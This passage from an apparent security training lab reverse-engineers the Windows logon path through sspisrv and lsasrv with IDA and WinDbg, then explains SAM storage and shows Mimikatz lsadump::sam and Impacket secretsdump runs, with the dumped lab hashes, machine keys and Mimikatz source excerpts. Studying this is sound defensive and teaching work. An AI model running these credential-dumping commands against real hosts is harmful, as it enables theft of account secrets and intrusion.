[RpcServerRegisterIf3](https://learn.microsoft.com/en-us/windows/win32/api/rpcdce/nf-rpcdce-rpcserverregisterif3)'s first argument is a MIDL-generated structure that indicates the interface to register (`RPC_SERVER_INTERFACE`).

```cpp
RPC_STATUS RpcServerRegisterIf3(
  [in]           RPC_IF_HANDLE      IfSpec,
  [in, optional] UUID               *MgrTypeUuid,
  [in, optional] RPC_MGR_EPV        *MgrEpv,
  [in]           unsigned int       Flags,
  [in]           unsigned int       MaxCalls,
  [in]           unsigned int       MaxRpcSize,
  [in, optional] RPC_IF_CALLBACK_FN *IfCallback,
  [in, optional] void               *SecurityDescriptor
);
```

Looking into `RPC_IF_HANDLE_1800052F0`, once interpreted into a structure of type `RPC_SERVER_INTERFACE`, we can quickly notice the same `InterfaceId` that we found during `sspicli.dll` analysis, i.e., `4f32adc8-6052-4a04-8701-293ccf2096f0`. We can also notice a reference to the **`off_180004330`** structure, which corresponds to `InterpreterInfo`.

```text
.rdata:00000001800052F0 ; RPC_SERVER_INTERFACE RPC_IF_HANDLE_1800052F0
.rdata:00000001800052F0 RPC_IF_HANDLE_1800052F0 dd 60h                  ; Length
.rdata:00000001800052F0                                         ; DATA XREF: SspiSrvInitialize+F3↑o
.rdata:00000001800052F0                                         ; .rdata:off_180004330↑o
.rdata:00000001800052F4                 dd 4F32ADC8h            ; InterfaceId.SyntaxGUID.Data1
.rdata:00000001800052F8                 dw 6052h                ; InterfaceId.SyntaxGUID.Data2
.rdata:00000001800052FA                 dw 4A04h                ; InterfaceId.SyntaxGUID.Data3
.rdata:00000001800052FC                 db 87h, 1, 29h, 3Ch, 0CFh, 20h, 96h, 0F0h; InterfaceId.SyntaxGUID.Data4
.rdata:0000000180005304                 dw 1                    ; InterfaceId.SyntaxVersion.MajorVersion
.rdata:0000000180005306                 dw 0                    ; InterfaceId.SyntaxVersion.MinorVersion
.rdata:0000000180005308                 dd 8A885D04h            ; TransferSyntax.SyntaxGUID.Data1
.rdata:000000018000530C                 dw 1CEBh                ; TransferSyntax.SyntaxGUID.Data2
.rdata:000000018000530E                 dw 11C9h                ; TransferSyntax.SyntaxGUID.Data3
.rdata:0000000180005310                 db 9Fh, 0E8h, 8, 0, 2Bh, 10h, 48h, 60h; TransferSyntax.SyntaxGUID.Data4
.rdata:0000000180005318                 dw 2                    ; TransferSyntax.SyntaxVersion.MajorVersion
.rdata:000000018000531A                 dw 0                    ; TransferSyntax.SyntaxVersion.MinorVersion
.rdata:000000018000531C                 db 4 dup(0)
.rdata:0000000180005320                 dq offset unk_180004AF0 ; DispatchTable
.rdata:0000000180005328                 dd 0                    ; RpcProtseqEndpointCount
.rdata:000000018000532C                 db 4 dup(0)
.rdata:0000000180005330                 dq 0                    ; RpcProtseqEndpoint
.rdata:0000000180005338                 dq 0                    ; DefaultManagerEpv
.rdata:0000000180005340                 dq offset off_1800043D0 ; InterpreterInfo
.rdata:0000000180005348                 dd 6000000h             ; Flags
.rdata:000000018000534C                 db 4 dup(0)
```

The `InterpreterInfo`, which is a structure of type [MIDL_SERVER_INFO](https://github.com/reactos/reactos/blob/20494b84efc05c6d9d5ac4cc1618fe4f1269c22e/sdk/include/psdk/rpcndr.h#L449C1-L459C40), stores information about the RPC `DispatchTable` at offset `off_180004180`.

```text
.rdata:00000001800043D0 stru_1800043D0  dq offset off_180004330 ; pStubDesc
.rdata:00000001800043D0                                         ; DATA XREF: .rdata:00000001800043B8↑o
.rdata:00000001800043D0                                         ; .rdata:RPC_IF_HANDLE_1800052F0↓o
.rdata:00000001800043D8                 dq offset off_180004180 ; DispatchTable		<----
.rdata:00000001800043E0                 dq offset unk_180005CC2 ; ProcString
.rdata:00000001800043E8                 dq offset unk_180005C98 ; FmtStringOffset
.rdata:00000001800043F0                 dq 0                    ; ThunkTable
.rdata:00000001800043F8                 dq offset unk_180006770 ; pTransferSyntax
.rdata:0000000180004400                 dq 2                    ; nCount
.rdata:0000000180004408                 dq offset unk_180004D60 ; pSyntaxInfo
```

If we follow `DispatchTable` at offset `off_180004160`, we will see all available RPC functions. The `SspirLogonUser` function corresponds to opcode `12`.

```text
.rdata:0000000180004180 off_180004180   dq offset SspirConnectRpc
.rdata:0000000180004180                                         ; DATA XREF: .rdata:stru_1800043D0↓o
.rdata:0000000180004188                 dq offset SspirDisconnectRpcAsync
.rdata:0000000180004190                 dq offset SspirDisconnectRpcAsync
.rdata:0000000180004198                 dq offset SspirCallRpc
.rdata:00000001800041A0                 dq offset SspirAcquireCredentialsHandle
.rdata:00000001800041A8                 dq offset SspirFreeCredentialsHandle
.rdata:00000001800041B0                 dq offset SspirProcessSecurityContext
.rdata:00000001800041B8                 dq offset SspirDeleteSecurityContext
.rdata:00000001800041C0                 dq offset SspirSslQueryCredentialsAttributes
.rdata:00000001800041C8                 dq offset SspirNegQueryContextAttributes
.rdata:00000001800041D0                 dq offset SspirSslSetCredentialsAttributes
.rdata:00000001800041D8                 dq offset SspirApplyControlToken
.rdata:00000001800041E0                 dq offset SspirLogonUser
.rdata:00000001800041E8                 dq offset SspirLookupAccountSid
.rdata:00000001800041F0                 dq offset SspirGetUserName
.rdata:00000001800041F8                 dq offset SspirGetInprocDispatchTable
```

Let’s take a look at the `SspirLogonUser` function. We can see that it executes the dispatch function at offset `v16 + 0x70` (v16 + 122), with `v16` set to `gLsapSspiExtension`.

```cpp
__int64 __fastcall SspirLogonUser(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        unsigned int a4,
        int a5,
        __int64 a6,
        __int64 a7,
        unsigned int *a8,
        int a9,
        __int64 a10,
        __int64 a11,
        _QWORD *a12,
        __int64 a13,
        __int64 a14,
        _QWORD *a15,
        _QWORD *a16)
{

	// <SNIP>

  v16 = gLsapSspiExtension;

	// <SNIP>

  result = (*(__int64 (__fastcall **)(__int64, __int128 *, __int64, _QWORD, int, _DWORD, __int64, _QWORD, __int64, unsigned int *, int, __int64, __int64, __int64 *, __int64, __int64, __int64 *, __int64 *))(v16 + 112))(
             v34,
             &v35,
             a3,
             v25,
             a5,
             *(_DWORD *)a6,
             v23,
             *(_QWORD *)(a6 + 16),
             v33,
             a8,
             a9,
             v32,
             v31,
             &v26,
             v30,
             v29,
             &v27,
             v36);

	// <SNIP>
```

To find out which function will be executed, we can use kernel debugging for broader coverage across processes. The `ACADEMY-CATA-CREDACCESS1` VM is configured to allow its kernel to be debugged:

```shell
C:\Windows\system32>bcdedit /dbgsettings
key                     17w453pq9ywkm.1yr0ix03b4ouq.1lczherii3nye.i0btok7vwuxm
debugtype               NET
hostip                  10.129.240.249
port                    50001
dhcp                    Yes
The operation completed successfully.
```

Use `ACADEMY-CATA-CREDACCESS1` to kernel-debug the `ACADEMY-CATA-CREDACCESS2` machine. After `ACADEMY-CATA-CREDACCESS2` starts, open WinDbg, enter the port, key, and static IP address of `ACADEMY-CATA-CREDACCESS1`:

![](images/module-342-007.png)

Then configure the following debug settings on `ACADEMY-CATA-CREDACCESS1` with `bcdedit`:

```shell
C:\> bcdedit /dbgsettings net hostip:172.16.118.19 port:50001 key:f.f.f.f nodhcp
```

Then reboot `ACADEMY-CATA-CREDACCESS1` and wait for the debugging session to be established between the two machines.

If everything works correctly, the kernel debugging connection should be established, and you should see the following message in WinDbg:

```shell
<SNIP>

Using NET for debugging
Opened WinSock 2.0
Using IPv4 only.
Waiting to reconnect...
Connected to target 10.129.238.54 on port 50001 on local IP 10.129.240.249.
You can get the target MAC address by running .kdtargetmac command.
```

You can now break by using the `Alt + Del` key combination or by pressing the _Break_ button. The debugger should break at **`nt!DbgBreakPointWithStatus`**, and now we are able to interact with the system.


```shell
Kernel base = 0xfffff803`6a800000 PsLoadedModuleList = 0xfffff803`6b433e10
Debug session time: Wed Apr  1 16:05:49.242 2026 (UTC - 7:00)
System Uptime: 0 days 0:46:52.546
Break instruction exception - code 80000003 (first chance)
*******************************************************************************
*                                                                             *
*   You are seeing this message because you pressed either                    *
*       CTRL+C (if you run console kernel debugger) or,                       *
*       CTRL+BREAK (if you run GUI kernel debugger),                          *
*   on your debugger machine's keyboard.                                      *
*                                                                             *
*                   THIS IS NOT A BUG OR A SYSTEM CRASH                       *
*                                                                             *
* If you did not intend to break into the debugger, press the "g" key, then   *
* press the "Enter" key now.  This message might immediately reappear.  If it *
* does, press "g" and "Enter" again.                                          *
*                                                                             *
*******************************************************************************
nt!DbgBreakPointWithStatus:
fffff803`6ac1edc0 cc              int     3
```

In the following commands, we will first focus the context on the `LSASS.exe` process. The `.reload` command will load the symbols for the process in the current context, which in this case are the symbols for `lsass.exe` and `sspisrv.dll`. Once the symbols are loaded, we can set a breakpoint on the `SspirLogonUser` function in the `sspisrv.dll` module. 

```shell
0: kd> !process 0 0 lsass.exe
PROCESS ffffc50fb6135080
    SessionId: 0  Cid: 028c    Peb: e940520000  ParentCid: 01ec
    DirBase: 116c08000  ObjectTable: ffffb50542177000  HandleCount: 1898.
    Image: lsass.exe

0: kd> .process /i /r /p ffffc50fb6135080
You need to continue execution (press 'g' <enter>) for the context
to be switched. When the debugger breaks in again, you will be in
the new process context.

0: kd> dx @$curprocess.Name
@$curprocess.Name : lsass.exe
    Length           : 0x9

0: kd> .reload /user /f

0: kd> bp sspisrv!SspirLogonUser
```

Once the kernel execution is resumed with the `g` command, the breakpoint set on `SspiSrv!SspirLogonUser` should be hit. The breakpoint can also be triggered by logging off and logging in again to `ACADEMY-CATA-CREDACCESS1`.

```shell
1: kd> g
Breakpoint 0 hit
SspiSrv!SspirLogonUser:
0033:00007ffe`d11b1720 4055            push    rbp
```


If we synchronize the decompilation view with the disassembly view, we can see that the execution of the pointer `v16 + 0x70` occurs at offset `0x1966` in `SspiSrv.dll`. Since the call is indirect, a Control Flow Guard check is performed through the dispatch function `__guard_xfg_dispatch_icall_fptr`, which verifies that the target is present in the CFG bitmap.

![](images/module-342-008.png)

We can use the offset obtained from IDA and jump directly to it once the breakpoint is hit.

```shell
1: kd> g SspiSrv+0x1966
SspiSrv!SspirLogonUser+0x246:
0033:00007ffe`d11b1966 ff154c410000    call    qword ptr [SspiSrv!_guard_xfg_dispatch_icall_fptr (00007ffe`d11b5ab8)]
```

Use the `g` command and `WinDbg` will hit the breakpoint we just set.

The CFG validation functions, including `__guard_xfg_dispatch_icall_fptr`, always verify the value stored in the `RAX` register. Inspecting this register will therefore reveal the function referenced by `v16 + 0x70` that is about to be executed. We can use the `u rax` command to print assembly instructions at the `rax` address. As we can see, it is the `SspiExLogonUser` function from `lsasrv.dll` that is intended to be executed.

```shell
1: kd> u rax l1
lsasrv!SspiExLogonUser:
00007ffe`d1c34260 4055            push    rbp
```

When looking into the `SspirLogonUser` function, we saw that it was calling the function at address `gLsapSspiExtension+0x70`. Let’s print the `gLsapSspiExtension` pointer value and its associated symbol:

```shell
1: kd> dqs gLsapSspiExtension L1
00007ffe`d11b8610  00007ffe`d1d6f730 lsasrv!LsapSspiExtensionFunctions
```

`gLsapSspiExtension` points to `lsasrv!LsapSspiExtensionFunctions`, which is the SSPI extension RPC dispatch table registered by `lsasrv.dll` to handle RPC calls coming through the `sspirpc` RPC interface whose ID is `4f32adc8-6052-4a04-8701-293ccf2096f0`.

```shell
0: kd> dqs lsasrv!LsapSspiExtensionFunctions
00007ffe`d1d6f730  00007ffe`d1c3f1c0 lsasrv!LsapAllocate
00007ffe`d1d6f738  00007ffe`d1c3e9e0 lsasrv!LsapFree
00007ffe`d1d6f740  00007ffe`d1c429e0 lsasrv!SspiExRpcRundown
00007ffe`d1d6f748  00007ffe`d1c29ef0 lsasrv!SspiExConnectRpc
00007ffe`d1d6f750  00007ffe`d1c2c3c0 lsasrv!SspiExCallRpc
00007ffe`d1d6f758  00007ffe`d1c2f9c0 lsasrv!SspiExAcquireCredentialsHandle
00007ffe`d1d6f760  00007ffe`d1c39760 lsasrv!SspiExFreeCredentialsHandle
00007ffe`d1d6f768  00007ffe`d1c193f0 lsasrv!SspiExProcessSecurityContext
00007ffe`d1d6f770  00007ffe`d1c19100 lsasrv!SspiExDeleteSecurityContext
00007ffe`d1d6f778  00007ffe`d1cd0fb0 lsasrv!SspiExSslQueryCredentialsAttributes
00007ffe`d1d6f780  00007ffe`d1cd0ee0 lsasrv!SspiExNegQueryContextAttributes
00007ffe`d1d6f788  00007ffe`d1cd1080 lsasrv!SspiExSslSetCredentialsAttributes
00007ffe`d1d6f790  00007ffe`d1c70910 lsasrv!SspiExApplyControlToken
00007ffe`d1d6f798  00007ffe`d1cd0cb0 lsasrv!SspiExLookupAccountSid
00007ffe`d1d6f7a0  00007ffe`d1c34260 lsasrv!SspiExLogonUser
00007ffe`d1d6f7a8  00007ffe`d1c1c750 lsasrv!SspiExGetUserName
```

`lsasrv!LsapSspiExtensionFunctions+0x70` indeed corresponds to the `SspiExLogonUser` function.

```shell
0: kd> dqs lsasrv!LsapSspiExtensionFunctions+0x70 l1
00007ffe`d1d6f7a0  00007ffe`d1c34260 lsasrv!SspiExLogonUser
```

By analyzing the `SspiExLogonUser` function in `lsasrv`, we can observe that it validates flags and calls `LsapAuApiDispatchLogonUser` at offset `0x315` from `SspiExLogonUser`.

```cpp
__int64 __fastcall SspiExLogonUser(
        void *a1,
        struct _CLIENT_ID *a2,
        __int128 *a3,
        enum _SECURITY_LOGON_TYPE a4,
        unsigned int a5,
        unsigned int a6,
        void *a7,
        _DWORD *a8,
        __int128 *a9,
        int *a10,
        unsigned int a11,
        void *a12,
        _DWORD *a13,
        _QWORD *a14,
        _DWORD *a15,
        _LUID *a16,
        _QWORD *a17,
        __int128 *a18)
{
	// <SNIP>

	    v33 = LsapAuApiDispatchLogonUser(
            (__int64)&v70,
            (__int64)v59,
            v87,
            v56[0],
            (ULONG *)(((unsigned __int64)&v58 + 4) & -(__int64)(v27 != 0)));

	// <SNIP>
```



The `LsapAuApiDispatchLogonUser` function obtains the address of the authentication package function using `SpmpValidRequest` and then makes a call using the `LsapCallAuthPackageForLogon` function.

```cpp
NTSTATUS __fastcall LsapAuApiDispatchLogonUser(__int64 a1, __int64 a2, void *a3, char a4, ULONG *a5)
{

	// <SNIP>

	  if ( v20 >= 0 )
    PrivilegeSetFromToken = LsapCallAuthPackageForLogon(
                              v80,
                              (_DWORD)valid,
                              v98,
                              v81,
                              v97,
                              v14,
                              (__int64)LocallyUniqueId,
                              (__int64)&v79,
                              (__int64)&ExpirationTime,
                              (__int64)&v84,
                              (__int64)&v85,
                              (__int64)&P,
                              (__int64)&v111,
                              (__int64)&v94);

	// <SNIP>
```

[LsapCallAuthPackageForLogon](https://learn.microsoft.com/en-us/windows/win32/api/ntsecpkg/nc-ntsecpkg-lsa_ap_call_package) is responsible for dispatching the logon request to the appropriate [authentication package](https://learn.microsoft.com/en-us/windows/win32/secauthn/authentication-packages) by invoking that package's [LsaApLogonUser](https://learn.microsoft.com/en-us/windows/win32/api/ntsecpkg/nc-ntsecpkg-lsa_ap_logon_user) (or equivalent) callback. When a logon attempt is initiated, the LSA collects the caller's credentials and context, such as the logon type, origin, and authentication data, and then calls this function to forward that information to the appropriate registered authentication package (e.g., `kerberos.dll` or `msv1_0.dll`). 

The following diagram shows the key stakeholders we analyzed who are involved in the login process:

![Winlogon Auth Diagram](images/module-342-009.png)


# NTLM
---

NTLM is a challenge-response authentication protocol used primarily with local accounts and, in some environments, as a fallback when Kerberos cannot be used. Instead of sending the cleartext password, the client proves it knows the secret by computing a response from the NT password hash and a server-provided challenge. On Windows, this verification is handled by the [MSV1_0 authentication package](https://learn.microsoft.com/en-us/windows/win32/secauthn/msv1-0-authentication-package), which runs inside `lsass.exe` and performs the required hash and response validation during logon.

![](images/module-342-011.png)

The `MSV1_0` authentication package pulls account details from the local `SAM` via `SamIGetUserLogonInformation2` and checks them against the password hash collected earlier. Encrypted user password hashes are stored in the user information structure within the registry value **"V"** under `HKEY_LOCAL_MACHINE\SAM\SAM\Domains\Account\Users\<UserRID>`. The hash is protected using either a DES plus AES scheme or a DES plus RC4 scheme. The DES key is derived from the user's RID, while the AES or RC4 key is decrypted from the `SAM\Domains\Account\F` value structure using the system key, which is computed from values stored under `\SYSTEM\ControlSet001\Control\Lsa`.

![](images/module-342-010.png)

Since the `SAM` contains account metadata in addition to password hashes, adversaries may try to extract credential material from the Security Account Manager. In practice, this often involves recovering local NTLM credential material by dumping the `SAM` and then decrypting the stored hashes using keys derived from the SYSTEM hive.

Common tools that can be used to retrieve credential material from the `SAM`:

- **Mimikatz `lsadump::sam`**: Retrieves local account credential material from the `SAM`, usually by loading the `SAM` and `SYSTEM` registry hives and using the system boot key to decrypt the stored NTLM password hashes. This is commonly used in authorized post-exploitation or forensic triage to recover local account hashes for offline analysis.

- **Impacket `secretsdump.py`**: Extracts credentials from offline registry hives or from a live target when allowed, including local `SAM` NTLM hashes and other related secrets. In this scenario, it is typically used to read the encrypted hash material from `SAM` and decrypt it using keys derived from the `SYSTEM` hive.


# NTLM Credentials Attacks & Detections
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click on "<code>Click here to spawn the target system!</code>". Then, RDP into the target IP using the provided credentials. Most of the actions and commands covered from this point through the end of the section can be replicated on the target system, providing a more complete understanding of the topics presented.</p>
    </div>
</div>

<u>Inside the test VM, the compiled sample program and tooling are available at the following paths:</u>

- **PsExec64.exe**: `C:\Users\Administrator\Desktop\SysinternalsSuite\PsExec64.exe`
- **mimikatz.exe**: `C:\Users\Administrator\Desktop\mimikatz_trunk\x64\mimikatz.exe`
- **secretsdump.py**: `C:\Users\Administrator\Desktop\impacket-master\examples\secretsdump.py`

---
## Mimikatz `lsadump::sam`

The Mimikatz module `lsadump::sam` is used to extract local Security Account Manager (SAM) password hashes. It can operate either **live**, by reading from the registry on the target system, or **offline**, by processing saved registry hive backups.

```shell
C:\Users\Administrator\Desktop\mimikatz_trunk\x64>whoami
nt authority\system

C:\Users\Administrator\Desktop\mimikatz_trunk\x64>mimikatz.exe

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # lsadump::sam
Domain : DC01
SysKey : e1506c987358acb070a8381b09ec0ec4
Local SID : S-1-5-21-1024661597-1383920694-2046359202

SAMKey : 8b6769117b9d454ebb86cdedb4c5e942

RID  : 000001f4 (500)
User : Administrator
  Hash NTLM: d15d957e970f5f1eca429ab1aab5f04d

RID  : 000001f5 (501)
User : Guest

RID  : 000001f7 (503)
User : DefaultAccount

RID  : 000001f8 (504)
User : WDAGUtilityAccount
```

Internally, `lsadump::sam` is implemented in the [`kuhl_m_lsadump_sam` function](https://github.com/gentilkiwi/mimikatz/blob/306bc6b43099c7b698f2898401fddbded6a630c8/mimikatz/modules/kuhl_m_lsadump.c#L32), located within Mimikatz’s [`lsadump` module source code on GitHub](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kuhl_m_lsadump.c#L32).

```c
const KUHL_M_C kuhl_m_c_lsadump[] = {
	{kuhl_m_lsadump_sam,		L"sam",			L"Get the SysKey to decrypt SAM entries (from registry or hives)"},
	{kuhl_m_lsadump_secrets,	L"secrets",		L"Get the SysKey to decrypt SECRETS entries (from registry or hives)"},
	{kuhl_m_lsadump_cache,		L"cache",		L"Get the SysKey to decrypt NL$KM then MSCache(v2) (from registry or hives)"},
	{kuhl_m_lsadump_lsa,		L"lsa",			L"Ask LSA Server to retrieve SAM/AD entries (normal, patch on the fly or inject)"},
	{kuhl_m_lsadump_trust,		L"trust",		L"Ask LSA Server to retrieve Trust Auth Information (normal or patch on the fly)"},
	{kuhl_m_lsadump_bkey,		L"backupkeys",	NULL},
	{kuhl_m_lsadump_rpdata,		L"rpdata",		NULL},
	{kuhl_m_lsadump_dcsync,		L"dcsync",		L"Ask a DC to synchronize an object"},
	{kuhl_m_lsadump_dcshadow,	L"dcshadow",	L"They told me I could be anything I wanted, so I became a domain controller"},
	{kuhl_m_lsadump_setntlm,	L"setntlm",		L"Ask a server to set a new password/ntlm for one user"},
	{kuhl_m_lsadump_changentlm,	L"changentlm",	L"Ask a server to set a new password/ntlm for one user"},
	{kuhl_m_lsadump_netsync,		L"netsync",		L"Ask a DC to send current and previous NTLM hash of DC/SRV/WKS"},
	{kuhl_m_lsadump_packages,	L"packages",	NULL},
	{kuhl_m_lsadump_mbc,		L"mbc",			NULL},
	{kuhl_m_lsadump_zerologon,	L"zerologon",	NULL},
	{kuhl_m_lsadump_update_dc_password, L"postzerologon",	NULL},
};

const KUHL_M kuhl_m_lsadump = {
	L"lsadump", L"LsaDump module", NULL,
	ARRAYSIZE(kuhl_m_c_lsadump), kuhl_m_c_lsadump, NULL, NULL
};
```

The `kuhl_m_lsadump_sam` function starts by checking whether paths to the `SYSTEM` and `SAM` hives were provided. If they are not, it switches to the online path by opening the appropriate registry keys and obtaining a handle through [`kull_m_registry_RegOpenKeyEx`](https://github.com/gentilkiwi/mimikatz/blob/306bc6b43099c7b698f2898401fddbded6a630c8/modules/kull_m_registry.c#L99). Since working with hive files generally corresponds to **offline** extraction from dumped artifacts, we will focus on the **live** execution flow, where `lsadump::sam` [directly accesses the registry](https://github.com/gentilkiwi/mimikatz/blob/306bc6b43099c7b698f2898401fddbded6a630c8/mimikatz/modules/kuhl_m_lsadump.c#L32).

```c
NTSTATUS kuhl_m_lsadump_sam(int argc, wchar_t * argv[])
{
	HANDLE hDataSystem, hDataSam;
	PKULL_M_REGISTRY_HANDLE hRegistry, hRegistry2;
	HKEY hSystem, hSam;
	BYTE sysKey[SYSKEY_LENGTH];
	LPCWSTR szSystem = NULL, szSam = NULL;

	if(kull_m_string_args_byName(argc, argv, L"system", &szSystem, NULL))
	{
		hDataSystem = CreateFile(szSystem, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
		if(hDataSystem != INVALID_HANDLE_VALUE)
		{
			if(kull_m_registry_open(KULL_M_REGISTRY_TYPE_HIVE, hDataSystem, FALSE, &hRegistry))
			{
				if(kuhl_m_lsadump_getComputerAndSyskey(hRegistry, NULL, sysKey))
				{
					if(kull_m_string_args_byName(argc, argv, L"sam", &szSam, NULL))
					{
						hDataSam = CreateFile(szSam, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
						if(hDataSam != INVALID_HANDLE_VALUE)
						{
							if(kull_m_registry_open(KULL_M_REGISTRY_TYPE_HIVE, hDataSam, FALSE, &hRegistry2))
							{
								kuhl_m_lsadump_getUsersAndSamKey(hRegistry2, NULL, sysKey);
								kull_m_registry_close(hRegistry2);
							}
							CloseHandle(hDataSam);
						}
						else PRINT_ERROR_AUTO(L"CreateFile (SAM hive)");
					}
				}
				kull_m_registry_close(hRegistry);
			}
			CloseHandle(hDataSystem);
		}
		else PRINT_ERROR_AUTO(L"CreateFile (SYSTEM hive)");

// <SNIP>
```

At a high level, the live path first opens the `SYSTEM` hive and derives the system key using [`kuhl_m_lsadump_getComputerAndSyskey`](https://github.com/gentilkiwi/mimikatz/blob/306bc6b43099c7b698f2898401fddbded6a630c8/mimikatz/modules/kuhl_m_lsadump.c#L303). That resulting key is then reused as input to [`kuhl_m_lsadump_getUsersAndSamKey`](https://github.com/gentilkiwi/mimikatz/blob/306bc6b43099c7b698f2898401fddbded6a630c8/mimikatz/modules/kuhl_m_lsadump.c#L336) to process the `SAM` hive.

```c
// <SNIP>

if(kull_m_registry_open(KULL_M_REGISTRY_TYPE_OWN, NULL, FALSE, &hRegistry))
		{
			if(kull_m_registry_RegOpenKeyEx(hRegistry, HKEY_LOCAL_MACHINE, L"SYSTEM", 0, KEY_READ, &hSystem))
			{
				if(kuhl_m_lsadump_getComputerAndSyskey(hRegistry, hSystem, sysKey))
				{
					if(kull_m_registry_RegOpenKeyEx(hRegistry, HKEY_LOCAL_MACHINE, L"SAM", 0, KEY_READ, &hSam))
					{
						kuhl_m_lsadump_getUsersAndSamKey(hRegistry, hSam, sysKey);
						kull_m_registry_RegCloseKey(hRegistry, hSam);
					}
					else PRINT_ERROR_AUTO(L"kull_m_registry_RegOpenKeyEx (SAM)");
				}
				kull_m_registry_RegCloseKey(hRegistry, hSystem);
			}
			kull_m_registry_close(hRegistry);
		}

// <SNIP>
```

The `kuhl_m_lsadump_getUsersAndSamKey` function derives the SAM key via [`kuhl_m_lsadump_getSamKey`](https://github.com/gentilkiwi/mimikatz/blob/306bc6b43099c7b698f2898401fddbded6a630c8/mimikatz/modules/kuhl_m_lsadump.c#L356) and then relies on [`kuhl_m_lsadump_getHash`](https://github.com/gentilkiwi/mimikatz/blob/306bc6b43099c7b698f2898401fddbded6a630c8/mimikatz/modules/kuhl_m_lsadump.c#L380-L383) to decrypt the per-user LM and NT hashes.

```cpp
// <SNIP>

if(kull_m_registry_RegOpenKeyEx(hRegistry, hSAMBase, L"SAM\\Domains\\Account", 0, KEY_READ, &hAccount))
	{
		if(kuhl_m_lsadump_getSamKey(hRegistry, hAccount, sysKey, samKey))
		{
			if(kull_m_registry_RegOpenKeyEx(hRegistry, hAccount, L"Users", 0, KEY_READ, &hUsers))
			{
				if(status = kull_m_registry_RegQueryInfoKey(hRegistry, hUsers, NULL, NULL, NULL, &nbSubKeys, &szMaxSubKeyLen, NULL, NULL, NULL, NULL, NULL, NULL))
				{
					szMaxSubKeyLen++;
					if(user = (wchar_t *) LocalAlloc(LPTR, (szMaxSubKeyLen + 1) * sizeof(wchar_t)))
					{
						for(i = 0; i < nbSubKeys; i++)
						{
							szUser = szMaxSubKeyLen;
							if(kull_m_registry_RegEnumKeyEx(hRegistry, hUsers, i, user, &szUser, NULL, NULL, NULL, NULL))
							{
								if(_wcsicmp(user, L"Names"))
								{
									if(swscanf_s(user, L"%x", &rid) != -1)
									{
										kprintf(L"\nRID  : %08x (%u)\n", rid, rid);
										if(status &= kull_m_registry_RegOpenKeyEx(hRegistry, hUsers, user, 0, KEY_READ, &hUser))
										{
											if(status &= kull_m_registry_QueryWithAlloc(hRegistry, hUser, L"V", NULL, (LPVOID *) &pUAv, NULL))
											{
												kprintf(L"User : %.*s\n", pUAv->Username.lenght / sizeof(wchar_t), (wchar_t *) (pUAv->datas + pUAv->Username.offset));
												kuhl_m_lsadump_getHash(&pUAv->LMHash, pUAv->datas, samKey, rid, FALSE, FALSE);
												kuhl_m_lsadump_getHash(&pUAv->NTLMHash, pUAv->datas, samKey, rid, TRUE, FALSE);
												kuhl_m_lsadump_getHash(&pUAv->LMHistory, pUAv->datas, samKey, rid, FALSE, TRUE);
												kuhl_m_lsadump_getHash(&pUAv->NTLMHistory, pUAv->datas, samKey, rid, TRUE, TRUE);
												LocalFree(pUAv);
											}
											kuhl_m_lsadump_getSupplementalCreds(hRegistry, hUser, samKey);
											kull_m_registry_RegCloseKey(hRegistry, hUser);
										}
										else PRINT_ERROR(L"kull_m_registry_RegOpenKeyEx user (%s)\n", user);

// <SNIP>
```

---
## Impacket `secretsdump`

[Impacket’s `secretsdump`](https://github.com/fortra/impacket/blob/c64818ca5afb5b68dfd882b362883be13ea0e42c/examples/secretsdump.py) script can extract credentials from a remote Windows host using several techniques, without deploying an agent or payload on the target. Depending on the target role and the chosen options, it can dump local secrets such as SAM hashes and LSA secrets, and when the target is a Domain Controller it can also retrieve domain credentials from `NTDS.DIT` using replication-based methods such as DCSync through DRSUAPI. It additionally supports an **offline** workflow where previously collected registry hives are parsed locally.

```shell
C:\Users\Administrator\Desktop\impacket-master\examples>python secretsdump.py CORP/Administrator:Passw0rd!@127.0.0.1

Impacket v0.12.0.dev1 - Copyright 2023 Fortra

[*] Target system bootKey: 0xe1506c987358acb070a8381b09ec0ec4
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:d15d957e970f5f1eca429ab1aab5f04d:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[-] SAM hashes extraction for user WDAGUtilityAccount failed. The account doesn't have hash information.
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
CORP\DC01$:aes256-cts-hmac-sha1-96:b7b0705d2a175cc7acefd6d043bbbd8b8bbbb6e0b44f389997b0d59610b560b9
CORP\DC01$:aes128-cts-hmac-sha1-96:d4f4fd493b5d6e26b90406a95e57fd28
CORP\DC01$:des-cbc-md5:aeda6e7f3d9126cd
CORP\DC01$:plain_password_hex:740832f2be8aabbaa1b40a0150d4375f9c99a1d4cc2203d64411982db27d61076eba36ab02aa25f3668004ac56df4650c3366592cc999d7d436c2cfafc5e977d9d0f9ae5c64e6cf82825cf0d51f502f8bcf0bcba4e329cd429981e6a4afa25232e02766d7ef54aa9f1109385094afc4aa3f665d3706ae7aeb64dc909068f4cf17aac5af10e8ddaece0648a014aa641e0c2b91c6b8ecf29cd46e172531cb55893d32b503b3118ea9a45b4bf54f77cf6eb1ead90662499315b3a5ff5f4061841f8c08bae74769642f2ac24ca0bb66e57ac1aa3985b81e350d07a4bb56e3e84cc6f900708e98e99cda79e180d6520cde8eb
CORP\DC01$:aad3b435b51404eeaad3b435b51404ee:a85981a4ba073ed96cdbffc91e016c5c:::
[*] DPAPI_SYSTEM
dpapi_machinekey:0x9453e533c1a187b6486b364745059b7a94950a16
